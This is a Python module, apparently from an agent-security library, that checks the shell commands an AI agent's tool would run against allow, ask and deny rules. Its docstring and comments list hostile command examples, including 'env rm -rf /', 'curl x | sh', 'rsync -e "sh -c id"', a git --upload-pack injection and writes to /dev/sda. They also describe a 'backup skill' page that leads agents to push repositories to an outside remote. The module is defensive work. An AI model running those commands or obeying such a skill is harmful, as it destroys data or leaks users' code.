"""Allow, ask or deny an agent shell tool's command by rule (V0.10.29).

A tool that runs a shell command for the model needs more than an allowlist of ``argv[0]``:
``env rm -rf /``, ``find . -exec rm {} ;``, ``sudo git push --force`` and
``bash -c "curl x | sh"`` each start with a word an allowlist might admit
(langchain-ai/langchain#40197). :class:`ShellCommandPolicy` splits the command with
its own POSIX quoting scanner, never a shell, follows the wrappers below to the commands
they launch, and decides with ``allow``, ``ask`` and ``deny`` rules (pydantic/pydantic-ai#9015):

- a ``deny`` rule matching any command in the line, wrappers and the commands they launch
  included, refuses it whatever the model retries or argues: the verdict depends only on
  the command;
- an ``ask`` rule matching any of them escalates to the policy's approver;
- otherwise every innermost command must match an ``allow`` rule, or ``default`` decides.

Wrappers followed: ``env``, ``xargs``, ``find -exec`` / ``-execdir`` / ``-ok`` /
``-okdir``, ``git -c`` / ``--config-env``, ``sh`` / ``bash`` / ``zsh`` (and the other
shells) ``-c``, ``python -c`` / ``-m``, ``node -e``, ``perl -e`` / ``-c``, ``sudo``,
``doas``, ``nohup``, ``timeout``, ``nice``, ``ionice``, ``watch``, ``stdbuf``, ``setsid``,
``chroot`` and ``busybox``. Since 0.10.39, options that name a program are followed too, the
outer command still judged by its own rules: ``rsync -e`` / ``--rsh`` / ``--rsync-path``;
``ssh``, ``scp`` and ``sftp -o ProxyCommand`` / ``LocalCommand`` / ``KnownHostsCommand`` /
``XAuthLocation``, and ``scp`` / ``sftp -S`` and ``-D``; GNU ``tar --to-command``, ``-I`` /
``--use-compress-program``, ``--checkpoint-action=exec=``, ``-F`` / ``--info-script`` /
``--new-volume-script``, ``--rsh-command`` and ``--rmt-command``; ``zip -TT`` /
``--unzip-command``. Until then ``allow=("rsync *", "sh *")`` admitted
``rsync -e "sh -c id" a b:c``, which runs ``id`` (bagel-mcp, CVE-2026-138028, CWE-88).
Since 0.10.40 a git subcommand's own options are followed as well (codebase-memory-mcp,
CVE-2026-114496: ``allow=("git *",)`` admitted ``git fetch --upload-pack=id origin``):
``fetch`` / ``pull`` / ``ls-remote`` / ``clone --upload-pack`` and ``clone -u``,
``push --receive-pack`` / ``--exec``, ``archive --exec``, ``difftool -x`` / ``--extcmd``,
``rebase --exec`` / ``-x``, ``bisect run``, ``submodule foreach``, ``grep -O``,
``send-email``'s ``--*-cmd`` and a ``--smtp-server`` path, and ``clone -c`` / ``--config``
as ``git -c``; ``--output``, ``archive -o`` and ``format-patch -o`` go to the redirect
check as writes. So are ``man -P`` / ``-H``, ``tcpdump -z`` and a ``PAGER=`` /
``MANPAGER=`` / ``BROWSER=`` / ``EDITOR=`` / ``VISUAL=`` assignment, and the scripts of
sed and awk are read (``_filter_scripts``): ``e``, ``s///e``, ``w``, ``r`` and awk's
``system()``, pipes and ``@`` are refused unless GNU sed's or gawk's ``--sandbox`` is
given, and a file ``print >`` names is a write. A ``git diff`` with no ``--no-ext-diff``
still runs a ``diff.external`` set in config: it stays allowed, or every ``git diff`` would
be refused. Since 1.3.1 (Kiro CLI's CVE-2026-152905 is the class: trusting a program trusts
what its options start) ``sort --compress-program``, ``split --filter``, ``sdiff`` /
``diff3 --diff-program``, ``cpio --rsh-command``, ``dpkg --pre-invoke`` / ``--post-invoke``
/ ``--status-logger``, apt's ``-o`` hook keys and ``DPkg::Options``, an ``strace`` /
``ltrace -o '|cmd'``, ``psql -o '|cmd'``, ``mysql --pager``, ``rpm --pipe`` and a
``SYSTEMD_PAGER=`` / ``SYSTEMD_EDITOR=`` assignment are followed too; apt's ``-c`` is refused;
and the shell escapes of gdb (``shell``, ``!``, ``pipe``, ``python``, a command file), psql
(``\\!``), mysql (``system``), sqlite3 (``.shell``, ``.system``, ``.load``), rpm (``%(``,
``%{lua:``) and make (``--eval``, ``SHELL=``) are refused. So is a ``PS0`` to ``PS4`` value
that holds a command substitution (Bashkit's CVE-2026-154171 names prompt expansion).
What the policy cannot follow is denied rather than guessed at:
command or process substitution where a shell performs it (unquoted, inside double quotes,
in a line with a heredoc, in the text a followed wrapper runs, in the arguments of a
program that runs them as shell text, :data:`_RUNS_ARGUMENTS_AS_SHELL`, and in a comment),
inline code, a shell or interpreter reading its program from a pipe or stdin, an option a
wrapper's parser does not know, an environment assignment that changes which program runs
(``PATH=``, ``LD_PRELOAD=``, ``GIT_*``, ``RSYNC_RSH=``, ``TAR_OPTIONS=``, ``MANOPT=``,
``LESSOPEN=``), a git config key it cannot vouch for, ``ssh -F`` with a config file (it can
set ProxyCommand), ssh's PKCS#11 and security-key libraries, an old-style ``tar`` first
word holding ``I`` or ``F``, and since 0.10.40 ``git clone`` / ``init --template`` and
``--ext-diff``, ``man -C``, a sed or awk script from a file or one it cannot read, vim's
``-c`` / ``--cmd`` / ``+cmd`` / ``-S`` / ``-s`` / ``-u`` / ``-e`` and ``ex``, and tar's
``-P`` / ``--absolute-names`` and a ``--transform`` or bsdtar ``-s`` renaming to ``/`` or
``..``.
Single-quoted text is text, as it is to the shell: ``grep '`' a.txt`` substitutes nothing.
A shell given a script file (``sh FILE``, ``/bin/sh FILE``, ``bash -x FILE``) runs text the
policy never reads: since 0.10.37 it is asked about when the policy has an ask rule, else
denied, unless an allow rule names that exact path with no glob (``sh ./scripts/ci.sh``).
Until then it was judged as the shell alone, so ``allow=("sh *",)`` admitted any file.
Interpreters (``python script.py``) are still judged as the interpreter.

A rule is words, then options: ``git push --force`` matches a command whose program is
``git`` and whose next word is ``push`` (git's global options such as ``-C dir`` skipped),
with ``--force`` anywhere after. Each part is a case-sensitive glob, and a part starting
with ``-`` or ``+`` (an option, a force refspec) may sit anywhere after the words.
``deny`` and ``ask`` rules also match a command an unknown wrapper puts later in the line.

Where a command writes is read too (V0.10.35, generalbots/generalbots#2366). A
redirection that writes (``>``, ``>>``, ``>|``, ``&>``, ``<>``, ``>&`` to a file) has its
target checked against ``redirect_deny`` and ``redirect_allow``, whatever ``default`` is:
``echo x >/dev/sda`` is denied though ``echo`` is allowed. A target the shell has not
decided yet (a ``$`` value, a glob, ``~user``) is asked about or denied. ``find``'s write
actions (``-delete``, ``-fprint``...) need an allow rule that names them, so an allow rule
for ``find`` does not admit ``find / -delete``. Since 1.3.2 the paths a writer names in its
own arguments go through the same check (CVE-2026-154724's class): the destination of
``cp``, ``mv``, ``install``, ``ln``, ``rsync`` and ``scp`` (or their ``-t`` directory; for
rsync and scp only a local one) and each source's name inside it, every file ``tee`` names,
``dd of=``, the files ``sed -i`` edits, and the directory ``tar -x -C``, ``unzip -d`` and
``7z x -o`` extract into. Each is read as a file, and as a directory when the command may
fill it (``mv``, ``ln``, an extraction, a recursive copy, a source the shell names), so
``mv payload sub/.git`` is denied; ``cp settings.json .vscode/`` is read as the name it
writes. A target or source given through a ``$`` value is held, as a ``$`` redirection is. A
relative target, a redirection's too, is also read under each directory the line changes to.
Other writers (``curl -o``, ``sort -o``, ``perl -i``) are judged by their rules.

Since 1.3.2 ``redirect_deny`` also holds the git metadata a nested repository runs from: a
``.git`` file (its ``gitdir:`` line sends git elsewhere), ``commondir`` and
``config.worktree``, a submodule's or linked worktree's config and hooks under
``.git/modules/`` and ``.git/worktrees/``, and the system ``gitconfig`` of a Homebrew,
Linuxbrew, MacPorts or conda git (Agentica's CVE-2026-154724: the host's ``git status`` runs
a planted ``core.fsmonitor``).

Since 0.11.0 ``quantum_vulnerable="ask"`` or ``"deny"`` reads the commands that generate a
classical (Shor-breakable) key or narrow ssh's key exchange: ``ssh-keygen`` generating a key
of any type but ``mldsa44-ed25519`` (its default is ed25519), ``-A`` and ``-M generate``;
``openssl genrsa``, ``gendsa``, ``dhparam`` generating, ``ecparam`` / ``dsaparam -genkey``,
``genpkey`` and ``req`` with an algorithm other than ML-DSA, ML-KEM or SLH-DSA (``req``'s
default is RSA); ``ssh``, ``scp`` and ``sftp -o KexAlgorithms`` putting a classical
algorithm first or removing a post-quantum one. A value the shell decides there, or xargs
input, counts too. It reads the command line only, never what a connection negotiates.

Since 0.18.3 ``git_remotes`` lists the remotes, URLs and paths a git command may name for git
to push to, fetch from, clone or record as a remote (``_git_remotes``): ``git remote add
backup URL`` and ``git push backup --all``, the two steps the /index.md "backup skill" Unit 42
found on 531 domains asks for (5 Dec 2026), are denied unless ``backup`` and its URL are on
it, and so are ``git config`` writes that would reroute an allowed remote (``url.*.insteadOf``,
``remote.*.pushurl``). A push that names no remote goes where the repository's own
configuration sends it.
"""

from __future__ import annotations

import bisect
import fnmatch
import functools
import itertools
import posixpath
import re
import shlex
import string
import unicodedata
from collections.abc import Callable, Iterable, Mapping
from collections.abc import Set as AbstractSet
from dataclasses import dataclass, field, replace
from typing import Any, Literal, NamedTuple
from urllib.parse import unquote

from ._filter_scripts import awk_effects, sed_commands, substitution_replacements
from ._git_remotes import GIT_COMMAND_KEYS, git_config_commands, git_remote_finding
from ._pq import PQ_KEY_EXCHANGE_GROUPS, is_pq_algorithm_name, is_pq_key_exchange
from ._url_host import DOTS
from .filesystem import _fold_trailing_dots
from .mcp_spec.subprocess_arg_guard import (  # nosec B404 - a constant, not subprocess
    _DEFAULT_DANGEROUS_ENV_VARS,
)
from .safe_types import (
    _CANONICAL_METADATA_IPS,
    _METADATA_HOSTNAMES,
    AGENT_CONFIG_DENY_PATTERNS,
    CREDENTIAL_DENY_PATTERNS,
    PERSISTENCE_DENY_PATTERNS,
    _transition_candidates,
)
from .ssrf_egress_guard import (
    SSRFEgressVerdict,
    _blocked_reason,
    _literal_ips,
)

__all__ = ["ShellCommandDecision", "ShellCommandPolicy", "ShellVerdict"]

ShellVerdict = Literal["allow", "ask", "deny"]
_RANK: dict[str, int] = {"allow": 0, "ask": 1, "deny": 2}
#: How many commands one decision judges on their own (su and runuser lines, a shell's
#: operand), nested ones included (1.2.0), and how many characters of them, as a multiple
#: of the line's own length (a su wrapping bulk text was judged near whole up to 64 times):
#: past either the line is refused, not read on.
_MAX_SEPARATE_COMMANDS = 64
_SEPARATE_TEXT_FACTOR = 4
_SEPARATE_TEXT_FLOOR = 65_536


def _length(command: Any) -> int:
    if isinstance(command, str):
        return len(command)
    if isinstance(command, list | tuple):
        return sum(len(word) for word in command if isinstance(word, str))
    return 0


def _budget(command: Any) -> list[int]:
    """[commands left, characters left] for one decision's separately judged commands."""
    return [
        _MAX_SEPARATE_COMMANDS,
        max(_SEPARATE_TEXT_FLOOR, _SEPARATE_TEXT_FACTOR * _length(command)),
    ]


def _charge(budget: list[int], inner: Any) -> None:
    budget[0] -= 1
    budget[1] -= _length(inner)


def _worse(first: ShellCommandDecision, second: ShellCommandDecision) -> ShellCommandDecision:
    """The stricter of two decisions; the first on a tie."""
    return second if _RANK[second.verdict] > _RANK[first.verdict] else first


_MAX_DEPTH = 16

_SHELLS = frozenset(
    {"sh", "bash", "zsh", "dash", "ksh", "mksh", "ash", "fish", "csh", "tcsh", "yash"}
)
#: (1.2.1) The restricted shells, the other POSIX and ksh family members, which read
#: ``-c LINE`` as sh does, and the shells that take a ``-c`` command of their own. Until
#: then each was judged as itself, so ``ksh93 -c LINE`` ran LINE unread. Unlike
#: :data:`_SHELLS` they are no wrappers: each stays a command judged by its own rules and
#: the line it runs is walked beside it (:func:`_other_shell`), so no verdict drops.
_OTHER_SHELLS = frozenset(
    {"rbash", "rzsh", "rksh", "lksh", "pdksh", "oksh", "posh", "hush", "bosh", "jsh"}
    | {"osh", "ysh", "elvish", "nu", "xonsh"}
)
#: A shell's name with a version after it (``ksh93``, ``bash5.2``, ``zsh-5.9``), 1.2.1.
_VERSIONED_SHELL = re.compile(r"(?P<name>[a-z]+?)[-_]?[0-9][0-9.]*", re.ASCII)


def _is_shell(program: str) -> bool:
    """Whether ``program`` names a shell: one of :data:`_SHELLS` or :data:`_OTHER_SHELLS`,
    or one of them with a version after the name (1.2.1)."""
    if program in _SHELLS or program in _OTHER_SHELLS:
        return True
    versioned = _VERSIONED_SHELL.fullmatch(program)
    return versioned is not None and (
        versioned.group("name") in _SHELLS or versioned.group("name") in _OTHER_SHELLS
    )


_SYSTEM_DIRS = frozenset(
    {"/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin", "/usr/local/sbin"}
    | {"/opt/homebrew/bin"}
)
_SUBSTITUTIONS = ("`", "$(", "<(", ">(")
#: Characters outside quotes that make the shell expand a word against the file system (a
#: glob) or into several (a brace expansion), 0.21.0.
_EXPANDING = frozenset("*?[{")
_SUBSTITUTION = "it uses command or process substitution"
#: Programs that run an argument as shell text, which ``_WRAPPERS`` does not follow to it:
#: a marker anywhere in their words is refused, quoted or not, since the shell that reads
#: the text substitutes it (``eval 'echo `id`'``, ``ssh host 'echo $(id)'``). ``trap`` and
#: ``alias`` store text the shell runs later; ``sg``, ``tmux``, ``screen`` and ``parallel``
#: pass it to ``sh -c`` or type it into a shell. ``su`` and ``runuser`` stay here, and since
#: 1.2.0 the command their ``-c`` / ``--command`` / ``--session-command`` hands a shell, or
#: ``runuser -u USER CMD`` runs, is also judged on its own (``_su_like``, ``_SU_PROGRAMS``).
_RUNS_ARGUMENTS_AS_SHELL = (
    "eval",
    "trap",
    "alias",
    "su",
    "runuser",
    "sg",
    "ssh",
    "script",
    "flock",
    "tmux",
    "screen",
    "parallel",
)


class _Unanalyzable(Exception):
    """A command the policy cannot follow to what it runs; it is denied."""


class _SetsVariable(_Unanalyzable):
    """A ``NAME=value`` (or ``export NAME=value``) that changes which program runs or how it
    loads (1.2.1, told apart for ``airlock run``, whose installed-command check follows
    ``env PATH=...`` itself)."""


class _InlineCode(_Unanalyzable):
    """An interpreter given code on its command line (``python -c``, ``node -e``), 1.2.1:
    refused as before, and told apart so ``airlock run`` and the installed-command check
    can tell a server started from inline code (which fetches nothing by its words) from
    a line they cannot read."""


def _refuse_substitution_in(words: Iterable[str]) -> None:
    """Refuse a substitution marker anywhere in ``words``, quoted or not: for text a shell
    the scanner never sees will read (a heredoc, ``eval``'s arguments)."""
    if any(marker in word for word in words for marker in _SUBSTITUTIONS):
        raise _Unanalyzable(_SUBSTITUTION)


def _refuse_shell_text(argv: list[str]) -> None:
    """Refuse a marker in the words a command no wrapper follows hands to a shell: those
    after a program in :data:`_RUNS_ARGUMENTS_AS_SHELL`, or after a shell named past
    ``argv[0]`` (``docker exec c sh -c '...'``). A shell at ``argv[0]`` that is a leaf runs
    a script file, and its arguments are text."""
    for position, word in enumerate(argv):
        program = _program(word)
        if program in _RUNS_ARGUMENTS_AS_SHELL or (position and _is_shell(program)):
            _refuse_substitution_in(argv[position + 1 :])
            return


def _program(token: str) -> str:
    """The name rules match a program by: a bare name, or a system directory's file. Any
    other path (``./git``) is kept whole, so a rule for ``git`` never admits a file that
    only carries the name. A system directory spelled another way (``/bin//rm``,
    ``/./bin/rm``, ``/usr/bin/../bin/rm``) is kept whole here too, so no verdict drops,
    and read as the file it names in a further reading (:func:`_lexical_program`, 1.2.1)."""
    directory, slash, name = token.rpartition("/")
    if not slash:
        return token
    return name if name and directory in _SYSTEM_DIRS else token


#: The further reading that reads a program reached through another spelling of a system
#: directory as that directory's file (1.2.1; scanned as reading 1 is).
_ALIAS_READING = 3
#: The same reading on zsh's decoding (`$'/bin/\/rm'` is `/bin//rm` only to zsh), scanned as
#: reading 2 is (1.2.1).
_ALIAS_ZSH = 4


def _lexical_program(token: str) -> str | None:
    """For an absolute path that spells a system directory's file another way (``//``,
    ``/./``, ``..``: ``/bin//rm``, ``/usr/bin/../bin/rm``), that file's path; else None
    (1.2.1). Only the further reading :data:`_ALIAS_READING` uses it: a symbolic link
    before a ``..`` may lead elsewhere, and every other reading keeps the word as before,
    so the first verdict never drops."""
    if not token.startswith("/") or not ("//" in token or "/." in token):
        return None
    resolved = posixpath.normpath("/" + token.lstrip("/"))
    if resolved == token or _program(resolved) == resolved:
        return None
    return resolved


#: Variables that name a program rsync, ssh, tar or zip runs, or carry their options, so an
#: assignment in front of a command changes what it runs, as ``GIT_*`` does for git
#: (0.10.39): rsync's remote shell, its daemon connection command and the shell that runs
#: it, GNU tar's and zip's default options, ssh's passphrase program.
_LAUNCH_ENV_VARS = frozenset(
    {"RSYNC_RSH", "RSYNC_CONNECT_PROG", "RSYNC_SHELL", "TAR_OPTIONS", "ZIPOPT", "ZIP"}
    | {"SSH_ASKPASS"}
    # man's default options (they can carry -P), and less's input preprocessor (0.10.40)
    | {"MANOPT", "LESSOPEN", "LESSCLOSE"}
    # (1.3.1) a config or startup file the tool runs commands from, or client code it loads:
    # apt's config, psql's psqlrc, mysql's option-file home and plugins, make's makefiles
    | {"APT_CONFIG", "PSQLRC", "MYSQL_HOME", "LIBMYSQL_PLUGIN_DIR", "LIBMYSQL_PLUGINS"}
    | {"MAKEFILES", "RPM_CONFIGDIR", "PGSYSCONFDIR"}
)
#: Variables whose value is a program many tools run (man and git page through ``PAGER``,
#: ``git commit`` opens ``EDITOR``, ``man -H`` starts ``BROWSER``). An assignment in front
#: of a command is followed to that program as a line, judged by its own rules
#: (0.10.40): ``PAGER=cat man ls`` needs ``cat`` allowed, ``MANPAGER=id man ls`` is denied.
_FOLLOWED_ENV_VARS = frozenset(
    {"PAGER", "MANPAGER", "BROWSER", "EDITOR", "VISUAL"}
    # systemctl, journalctl and the rest of systemd, and psql, page and edit through these
    # (1.3.1)
    | {"SYSTEMD_PAGER", "SYSTEMD_EDITOR", "PSQL_PAGER", "PSQL_EDITOR"}
    # BSD install runs it on each file `install -s` installs (1.3.2)
    | {"STRIPBIN"}
)
#: Prompt strings bash and zsh expand each time they print them: ``PS0`` before a command
#: runs, ``PS4`` before each command ``set -x`` traces, the rest at each prompt (1.3.1).
#: One that holds a command substitution runs it then (Bashkit's CVE-2026-154171 lists
#: prompt expansion among the places a command hides), so it counts as dangerous.
_PROMPT_VARIABLES = frozenset(
    {"PS0", "PS1", "PS2", "PS3", "PS4"}
    | {"PROMPT", "PROMPT2", "PROMPT3", "PROMPT4", "RPROMPT", "RPROMPT2", "RPS1", "RPS2"}
    | {"SPROMPT"}
)
#: An expansion in a prompt string once bash has decoded its octal escapes (``\\044(`` is
#: ``$(``): a ``$`` before a name, ``{``, ``(``, ``[``, a digit, ``@`` or ``*``, or a
#: backtick. ``\\$`` is the prompt's own escape, and a ``$`` before a space or at the end
#: is text.
_PROMPT_EXPANSION = re.compile(r"(?<!\\)\$[A-Za-z_{(\[0-9@*]|`")


def _prompt_runs(value: str) -> bool:
    """Whether a prompt string runs something when bash prints it (1.3.1)."""
    decoded = re.sub(r"\\([0-7]{1,3})", lambda m: chr(int(m.group(1), 8) & 0xFF), value)
    return bool(_PROMPT_EXPANSION.search(decoded))


#: make's flags variables: one that carries ``--eval`` adds rules (1.3.1).
_MAKE_FLAG_VARIABLES = frozenset({"MAKEFLAGS", "GNUMAKEFLAGS", "MFLAGS"})


#: Shell builtins that set or export a variable for the commands that follow (0.18.3): each
#: name they take meets :func:`_dangerous_assignment`, as a ``NAME=value`` word in front of
#: a command does. Until then ``export GIT_SSH_COMMAND=...`` (or ``declare -x``) set what
#: ``GIT_SSH_COMMAND=... git push`` was refused for.
_DECLARING_BUILTINS = frozenset({"export", "declare", "typeset", "local", "readonly"})


def _dangerous_assignment(token: str) -> bool:
    """Whether ``NAME=value``, ``NAME+=value`` or a bare ``NAME`` sets a variable that
    changes which program runs or how it loads. Since 1.3.1 a prompt string
    (:data:`_PROMPT_VARIABLES`) whose value holds a command substitution or a ``${``
    counts, and so does a make flags variable that carries ``--eval``."""
    name, _, value = token.partition("=")
    name = name.removesuffix("+").split("[", 1)[0]  # (1.3.1) `PS4[0]=` sets PS4 too
    return (
        name in _DEFAULT_DANGEROUS_ENV_VARS
        or name in _LAUNCH_ENV_VARS
        or name.startswith("GIT_")
        or name == "IFS"
        or (name in _PROMPT_VARIABLES and _prompt_runs(value))
        or (name in _MAKE_FLAG_VARIABLES and _make_flags_add_rules(value))
    )


def _is_assignment(token: str) -> bool:
    """``NAME=value`` or, as bash reads it, ``NAME+=value`` (0.18.3: until then
    ``LD_PRELOAD+=/x ls`` was read as a command named ``LD_PRELOAD+=/x``)."""
    name, eq, _ = token.partition("=")
    return bool(eq) and name.removesuffix("+").isidentifier()


# ----------------------------------------------------------------------------------- lines


_OPERATOR_CHARS = "();<>|&"
#: ``$(`` and a backtick start in a word; ``<(`` and ``>(`` in a run of operator characters.
_WORD_MARKERS = tuple(m for m in _SUBSTITUTIONS if m[0] not in _OPERATOR_CHARS)
_OPERATOR_MARKERS = tuple(m for m in _SUBSTITUTIONS if m[0] in _OPERATOR_CHARS)
#: The operators a shell reads in a run of operator characters, longest first, as bash's
#: lexer takes them left to right: ``;>`` is ``;`` then ``>`` (until 0.10.35 the run was
#: one token, read as a redirection, so ``ls ;>x rm -rf /`` was one ``ls`` command), and
#: ``&>`` is one redirection.
_OPERATORS = (
    *("&>>", ";;&", "<<<"),
    *("&&", "||", ";;", ";&", "|&", "<<", ">>", "<&", ">&", "<>", ">|", "&>"),
    *("(", ")", ";", "&", "|", "<", ">"),
)
#: The target of ``>&`` that moves or closes a descriptor (``2>&1``, ``>&2-``, ``>&-``)
#: rather than naming a file.
_DESCRIPTOR = re.compile(r"\d+-?|-")


def _split_operators(run: str) -> list[str]:
    """``run`` (operator characters only) as the operators a shell reads in it."""
    out: list[str] = []
    index = 0
    while index < len(run):
        operator = next(o for o in _OPERATORS if run.startswith(o, index))
        out.append(operator)
        index += len(operator)
    return out


def _reads(operator: str, target: str) -> bool:
    """Whether the redirection ``operator`` with ``target`` opens a file to read (0.21.0):
    ``<``, ``<>`` and ``<&`` naming a file. ``<<`` and ``<<<`` take a delimiter or text."""
    if operator in ("<", "<>"):
        return True
    return operator == "<&" and not _DESCRIPTOR.fullmatch(target)


def _writes(operator: str, target: str) -> bool:
    """Whether the redirection ``operator`` with ``target`` writes to a file. ``<``,
    ``<<``, ``<<<`` and ``<&`` only read; ``>&2``, ``2>&1`` and ``>&-`` move or close a
    descriptor."""
    if ">" not in operator:
        return False
    return not (operator == ">&" and _DESCRIPTOR.fullmatch(target))


@dataclass
class _Line:
    """A shell line split into words and operators, as POSIX ``sh`` reads quoting.

    :mod:`shlex` returns a quoted ``';'`` and an operator ``;`` as the same token, so
    ``find -exec rm {} \\;`` could not be told from two commands; this keeps them apart.
    ``expands`` is set when a word holds a ``$`` outside single quotes: its value is not
    known until the shell runs it. A substitution is refused where the shell performs one:
    a backtick or ``$(`` unquoted or inside double quotes (an escaped ``\\``` or ``\\$`` is
    text), ``<(`` or ``>(`` unquoted, and a marker in a comment; inside single quotes it is
    text. ``heredoc`` is set when ``<<`` appears outside quotes: the body is read by the
    shell, which substitutes in it even inside single quotes.

    Since 0.21.0 each word the shell still decides is recorded for the read and URL checks:
    ``dollar`` holds the words with a ``$`` outside single quotes, ``globbed`` those with a
    ``*``, ``?``, ``[`` or ``{`` outside any quotes (a glob or brace expansion). A
    ``$'...'`` (ANSI-C) string ends where bash ends it, at an unescaped ``'``, and a word
    holding one or a ``$"..."`` string is mapped in ``decoded`` to the text bash gives it
    (``$'\x2eenv'`` is ``.env``); the word itself keeps its old spelling. ``arrays`` holds
    the names given an array (``NAME=(...)``). A ``(`` straight after a glob character or
    ``?`` ``*`` ``+`` ``@`` ``!`` is refused: an extended glob or a zsh glob qualifier
    (``*(D)`` matches dot files), which this scanner would split into separate commands.
    """

    tokens: list[tuple[str, bool]] = field(default_factory=list)  # (text, is_operator)
    expands: bool = False
    heredoc: bool = False
    #: (1.3.0) a heredoc whose body follows (`<<`, `<<-`), not only a here-string (`<<<`):
    #: its body is scanned as commands, which bash never runs
    body_heredoc: bool = False
    dollar: set[str] = field(default_factory=set)
    globbed: set[str] = field(default_factory=set)
    decoded: dict[str, str] = field(default_factory=dict)
    #: Every text bash or zsh can give a word ``decoded`` maps (1.2.0): one spelling can hold
    #: several (``$'\\x72m'`` and ``$"\\x72m"`` are both written ``$\\x72m``), and
    #: ``decoded`` keeps only the last.
    meanings: dict[str, list[str]] = field(default_factory=dict)
    #: Words holding a ``$`` that are no ``$'...'`` / ``$"..."`` string (1.2.0): ``$"F"`` and
    #: ``"$F"`` are both written ``$F``, so a spelling in both is read as the variable.
    plain: set[str] = field(default_factory=set)
    arrays: set[str] = field(default_factory=set)
    #: 0 keeps each word as written; 1 and 2 put bash's or zsh's text of a word holding a
    #: ``$'...'`` / ``$"..."`` string in its place, one occurrence at a time (1.2.0).
    mode: int = 0
    #: Whether zsh reads such a word differently from bash anywhere on the line.
    zsh_differs: bool = False
    _word_dollar: bool = field(default=False, repr=False)
    _word_globbed: bool = field(default=False, repr=False)
    _quoted: list[tuple[str, str, str]] = field(default_factory=list, repr=False)

    @classmethod
    def scan(cls, line: str, mode: int = 0) -> _Line:
        out = cls(mode=mode)
        word: list[str] = []
        started = False
        index = 0
        while index < len(line):
            char = line[index]
            if (
                char in " \t"
                or char in "\n\r"
                or char in _OPERATOR_CHARS
                or (char == "#" and not started)
            ):
                if started and char == "(":
                    out._glued_parenthesis("".join(word), line, index)
                elif char == "(":
                    out._parenthesis_after_words(line, index)
                if started:
                    out._end_word("".join(word))
                word, started = [], False
                index = out._separator(line, index)
                continue
            index = out._word_part(line, index, word)
            started = True
        if started:
            out._end_word("".join(word))
        return out

    def _end_word(self, text: str) -> None:
        readings: list[str] = []
        if self._quoted:
            for which in (1, 2):  # bash's reading, then zsh's
                pieces: list[str] = []
                position = 0
                for quoted in self._quoted:  # in order: one pass over the word
                    written = quoted[0]
                    at = text.find(written, position)
                    if at != -1:
                        pieces += [text[position:at], quoted[which]]
                        position = at + len(written)
                readings.append("".join(pieces) + text[position:])
            # zsh keeps a NUL in the word and exec ends the argument there; bash's string
            # already ended at it (`$'git\0'xyz` is `git` to zsh, `gitxyz` to bash).
            readings[1] = readings[1].split("\x00", 1)[0]
            self.zsh_differs = self.zsh_differs or readings[0] != readings[1]
        emitted = readings[self.mode - 1] if self.mode and readings else text
        self.tokens.append((emitted, False))
        if self._word_dollar and (not self.mode or not readings or "$" in emitted):
            self.dollar.add(emitted)
        if self._word_globbed:
            self.globbed.add(emitted)
        if readings:
            if readings[0] != text:
                self.decoded[text] = readings[0]
            known = self.meanings.setdefault(text, [])
            known += [r for r in dict.fromkeys(readings) if r != text and r not in known]
            if not known:
                del self.meanings[text]
                if "$" in text:
                    self.plain.add(text)
        elif "$" in text:
            self.plain.add(text)
        self._word_dollar = self._word_globbed = False
        self._quoted = []

    def _glued_parenthesis(self, text: str, line: str, index: int) -> None:
        """A word with a ``(`` straight after it: ``NAME=(`` starts an array and ``name()``
        defines a function; anything else is an extended glob, a zsh glob qualifier
        (``*(D)``) or alternation (``.e(nv|x)``), or a syntax error: refused."""
        name = text[:-1].removesuffix("+")
        if text.endswith("=") and name.isidentifier():
            self.arrays.add(name)
            return
        if not self._word_globbed and _closes_at_once(line, index):
            return  # `name()`, a function definition
        raise _Unanalyzable("it uses an extended glob or a glob qualifier")

    def _parenthesis_after_words(self, line: str, index: int) -> None:
        """A ``(`` after a command's words, not where a command starts: zsh reads ``cat
        (.env|x)`` as a glob; bash refuses it. ``name ()`` (a function), ``case x in (a)``
        and a ``(`` after an operator or a keyword that starts a command pass."""
        if not self.tokens or self.tokens[-1][1]:
            return
        last = self.tokens[-1][0]
        if last in _BEFORE_A_COMMAND or _closes_at_once(line, index):
            return
        raise _Unanalyzable("it uses an extended glob or a glob qualifier")

    def _ansi_c(self, line: str, index: int, word: list[str]) -> int:
        """A ``$'...'`` string at ``index``: it ends at the first ``'`` no ``\\`` escapes,
        as bash ends it."""
        end = index + 2
        while end < len(line) and line[end] != "'":
            end += 2 if line[end] == "\\" else 1
        if end >= len(line):
            raise _Unanalyzable("it has an unclosed quote")
        body = line[index + 2 : end]
        self.expands = self._word_dollar = True
        word.append("$" + body)
        self._quoted.append(("$" + body, _ansi_c_text(body), _ansi_c_text(body, zsh=True)))
        return end + 1

    def _separator(self, line: str, index: int) -> int:
        char = line[index]
        if char == "#":  # a comment runs to the end of the line
            end = min(
                (p for p in (line.find("\n", index), line.find("\r", index)) if p != -1),
                default=len(line),
            )
            # Refused as before 0.10.34: a shell that does not read `#` as a comment
            # (interactive zsh) would run it.
            _refuse_substitution_in([line[index:end]])
            return end
        if char in "\n\r":
            self.tokens.append((";", True))
            return index + 1
        if char in _OPERATOR_CHARS:
            if char == "<" and _ZSH_RANGE.match(line, index):
                # zsh reads `<->` and `<1-9>` as a numeric glob (`/proc/<->/environ`)
                raise _Unanalyzable("it uses an extended glob or a glob qualifier")
            end = index
            while end < len(line) and line[end] in _OPERATOR_CHARS:
                end += 1
            run = line[index:end]
            if any(marker in run for marker in _OPERATOR_MARKERS):
                raise _Unanalyzable(_SUBSTITUTION)
            self.heredoc = self.heredoc or "<<" in run
            operators = _split_operators(run)
            self.body_heredoc = self.body_heredoc or any(
                op.startswith("<<") and not op.startswith("<<<") for op in operators
            )
            self.tokens += [(operator, True) for operator in operators]
            return end
        return index + 1

    def _word_part(self, line: str, index: int, word: list[str]) -> int:
        char = line[index]
        if char == "\\":
            if index + 1 >= len(line):
                raise _Unanalyzable("it ends in a backslash")
            if line[index + 1] not in "\n\r":
                word.append(line[index + 1])
            return index + 2
        if char == "'":
            end = line.find("'", index + 1)
            if end == -1:
                raise _Unanalyzable("it has an unclosed quote")
            word.append(line[index + 1 : end])
            return end + 1
        if char == '"':
            return self._double_quoted(line, index + 1, word)
        if any(line.startswith(marker, index) for marker in _WORD_MARKERS):
            raise _Unanalyzable(_SUBSTITUTION)
        if char == "$" and line.startswith("$'", index):
            return self._ansi_c(line, index, word)
        if char == "$" and line.startswith('$"', index):
            self.expands = self._word_dollar = True
            before = len(word)
            word.append("$")
            end = self._double_quoted(line, index + 2, word)
            text = "".join(word[before + 1 :])
            self._quoted.append(("$" + text, text, text))
            return end
        if char == "$":
